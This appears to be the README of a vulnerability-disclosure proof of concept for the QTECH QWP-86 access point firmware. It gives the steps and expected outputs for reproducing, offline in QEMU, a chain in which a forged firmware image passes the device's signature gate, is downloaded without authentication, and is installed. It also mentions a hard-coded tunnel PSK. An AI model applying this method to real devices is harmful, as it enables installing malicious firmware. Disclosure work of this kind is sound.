# B16-12 — QTECH QWP-86 v1.14.0-e: PoC and lab reproduction

Everything here runs offline against the downloaded firmware image inside QEMU. No real device was
touched and the IKEv2/MQTT part of the chain was not exercised (see "Limits").

| File | Purpose |
|---|---|
| `make_forged_image.py` | Builds an attacker-style sysupgrade image: repacks the extracted rootfs with a marker (`etc/rc.local`, `www/poc-marker.txt`), keeps the vendor `kernel`/`CONTROL`, replays the vendor trailer (metadata JSON + usign signature + ucert) and recomputes the two keyless CRC32 fields of the `FWx0` headers. |
| `emu/mkinit.py` | Packs the vendor rootfs (unmodified) plus lab-only entries into an uncompressed newc initramfs. |
| `emu/guest_poc.sh` | Runs inside the emulated AP and logs every step to the serial console (`==POC BEGIN==` … `==POC END==`). |
| `emu/run_vm.py` | Boots `qemu-system-aarch64 -M virt` (TCG, slirp `restrict=on`, ports forwarded to 127.0.0.1 only), performs the unauthenticated HTTP GET when the guest asks for it, and terminates QEMU. |
| `shots/` | `tools/shot/shot.py` specs of the five screenshots in `../image/`. |

## Reproduce

```sh
FW=<qtech_qwp-86_v1.14.0-e.bin>; RD=<this report dir>; W=<scratch dir>
mkdir -p "$W" && tar -xf "$FW" -C "$W" sysupgrade-qtech_qwp-86/{CONTROL,kernel,root}
unsquashfs -no-xattrs -d "$W/rootfs" "$W/sysupgrade-qtech_qwp-86/root"     # exit 2 (dev/console) is expected as non-root
python3 poc/make_forged_image.py "$FW" "$W/rootfs" <squashfs-tools bin dir> "$W" "$W/poc-forged.bin"
#   -> 16128824 bytes, sha256 18b6dde3807cb308247d393181df4afcf4abe0065557e02b5477d3fa51298eed
curl -fsSL -o "$W/Image.virt" https://downloads.openwrt.org/releases/23.05.5/targets/armsr/armv8/openwrt-23.05.5-armsr-armv8-generic-kernel.bin
echo "89b6ebd23c971afa069889974ad9b4186332cdbde962312cc0e7d6599232760f  $W/Image.virt" | sha256sum -c -
python3 poc/emu/mkinit.py "$W/rootfs" poc/emu "$W/poc-forged.bin" "$FW" "$W/lab.cpio"
python3 poc/emu/run_vm.py "$W/out" "$W/Image.virt" "$W/lab.cpio" "$W/poc-forged.bin"
```

What the guest PoC does, in order: show the boot-time tunnel configuration (hard-coded PSK included,
`rightauth=psk`, `rightid=%any`), show that `/usr/bin/ucert` is missing, validate the original image
(control), download the forged image through `ubus call wimark.firmware2 download` from a stand-in HTTP
server inside the guest (with a deliberately wrong `available_md5`), call `share` while the host fetches
`/fw_selfupgrade.bin` without credentials, run `/usr/libexec/validate_firmware_image`, `sysupgrade --test`
and the vendor `usign` on both images, and finally call `wimark.firmware2 upgrade` with `force_upgrade=false`.

## Expected results (from `../emulation_evidence/report_run/`)

| Step | Result |
|---|---|
| `validate_firmware_image` (vendor image) | `fwtool_signature: true`, `valid: true` |
| `usign` ucert signature vs. payload (vendor image) | `OK` |
| `download` with wrong MD5 | `Hashes do not match…`, file kept, state `IDLE` |
| `share` + `GET /fw_selfupgrade.bin` | HTTP 200, 16,128,824 bytes, no authentication |
| `validate_firmware_image` (forged image) | `fwtool_signature: true`, `valid: true` |
| `sysupgrade --test` (forged image) | exit 0 |
| `usign` ucert signature vs. payload (forged image) | `verification failed` |
| `upgrade {"force_upgrade":false}` | state `UPGRADING`, `sysupgrade` starts |

## Limits
- The generic kernel has no IPsec/UBI support: the IKEv2 handshake with the PSK, MQTT delivery and the
  NAND write are not emulated. The ubus calls that the controller messages map to were made directly.
- `selfupgrade2.lua` needs a `factory` MTD partition at start; the lab provides a 64 KiB mock.
- The forged image is only a proof that the gate accepts it; it is not bootable on real hardware.
